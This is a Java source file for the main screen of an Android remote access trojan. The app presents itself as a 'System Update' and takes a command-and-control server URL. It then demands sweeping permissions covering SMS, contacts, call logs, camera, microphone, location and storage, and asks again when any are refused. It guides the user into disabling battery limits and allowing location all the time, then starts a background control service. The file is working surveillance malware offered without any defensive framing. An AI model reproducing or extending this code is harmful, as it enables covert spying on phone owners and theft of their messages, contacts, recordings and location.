package com.example.rat;

import android.Manifest;
import android.app.Activity;
import android.app.AlertDialog;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.TextView;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {

    private static final String[] NEEDED = {
        Manifest.permission.INTERNET,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.READ_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.SEND_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.WRITE_EXTERNAL_STORAGE,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.RECEIVE_BOOT_COMPLETED
    };

    private EditText urlField;
    private TextView status;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        ll.setPadding(48, 96, 48, 48);

        TextView title = new TextView(this);
        title.setText("System Update");
        title.setTextSize(22);
        ll.addView(title);

        TextView info = new TextView(this);
        info.setText("\nServer URL (C2):");
        ll.addView(info);

        urlField = new EditText(this);
        urlField.setHint("http://192.168.43.1:5000");
        urlField.setTextSize(14);
        SharedPreferences prefs = getSharedPreferences("rat", MODE_PRIVATE);
        urlField.setText(prefs.getString("server", ""));
        ll.addView(urlField);

        Button save = new Button(this);
        save.setText("SAVE");
        save.setOnClickListener(v -> {
            SharedPreferences.Editor e = prefs.edit();
            e.putString("server", urlField.getText().toString().trim());
            e.apply();
            status.setText("Saved.");
        });
        ll.addView(save);

        status = new TextView(this);
        status.setText("\n");
        status.setTextSize(14);
        ll.addView(status);

        Button start = new Button(this);
        start.setText("START SERVICE");
        start.setOnClickListener(v -> startAll());
        ll.addView(start);

        Button batt = new Button(this);
        batt.setText("Allow background work (battery)");
        batt.setOnClickListener(v -> openBatterySettings());
        ll.addView(batt);

        Button loc = new Button(this);
        loc.setText("Grant background location");
        loc.setOnClickListener(v -> openBackgroundLocation());
        ll.addView(loc);

        setContentView(ll);
    }

    private void startAll() {
        String url = urlField.getText().toString().trim();
        if (!url.startsWith("http")) {
            status.setText("Set server URL first.");
            return;
        }
        getSharedPreferences("rat", MODE_PRIVATE)
            .edit().putString("server", url).apply();

        List<String> missing = new ArrayList<>();
        for (String p : NEEDED) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED)
                missing.add(p);
        }
        if (!missing.isEmpty()) {
            requestPermissions(missing.toArray(new String[0]), 100);
            return;
        }
        launchService();
    }

    private void launchService() {
        Intent i = new Intent(this, ControlService.class);
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
        else startService(i);
        status.setText("Service started.");
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] perms, int[] res) {
        super.onRequestPermissionsResult(code, perms, res);
        List<String> missing = new ArrayList<>();
        for (String p : NEEDED) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED)
                missing.add(p);
        }
        if (!missing.isEmpty() && code < 105) {
            requestPermissions(missing.toArray(new String[0]), 100 + 1);
        } else {
            launchService();
        }
    }

    private void openBatterySettings() {
        try {
            Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
            i.setData(Uri.parse("package:" + getPackageName()));
            startActivity(i);
        } catch (Exception e) {
            startActivity(new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS));
        }
    }

    private void openBackgroundLocation() {
        if (Build.VERSION.SDK_INT >= 29) {
            try {
                Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
                i.setData(Uri.parse("package:" + getPackageName()));
                startActivity(i);
                new AlertDialog.Builder(this)
                    .setMessage("Find Permissions -> Location -> Allow all the time")
                    .setPositiveButton("OK", null).show();
            } catch (Exception ignored) {}
        }
    }
}
